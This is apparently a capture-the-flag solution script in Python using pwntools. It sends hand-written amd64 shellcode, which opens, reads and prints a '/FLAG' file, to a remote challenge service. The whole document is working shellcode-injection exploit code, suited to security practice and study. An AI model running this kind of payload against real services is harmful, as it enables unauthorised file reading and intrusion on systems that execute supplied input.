from pwn import *

context.clear(arch = 'amd64')

shellcode_asm = """
    mov rax, 0x0047414c462f
    push rax
    mov rdi, rsp
    xor rsi, rsi
    xor rdx, rdx
    mov rax, 2
    syscall

    mov rdi, rax
    sub rsp, 0x40
    mov rsi, rsp
    mov rdx, 0x40
    xor rax, rax
    syscall

    mov rdi, 1
    mov rsi, rsp
    mov rdx, rax
    mov rax, 1
    syscall

    add rsp, 0x48
    mov rax, 60
    xor rdi, rdi
    syscall
"""
shellcode = asm(shellcode_asm)

HOST = "up.zoolab.org"
PORT = 12341

io = remote(HOST, PORT)

io.recvuntil(b"Enter your code> ")
io.send(shellcode)
flag_output = io.recvall(timeout=3)
print(flag_output.decode(errors='ignore'))
io.close()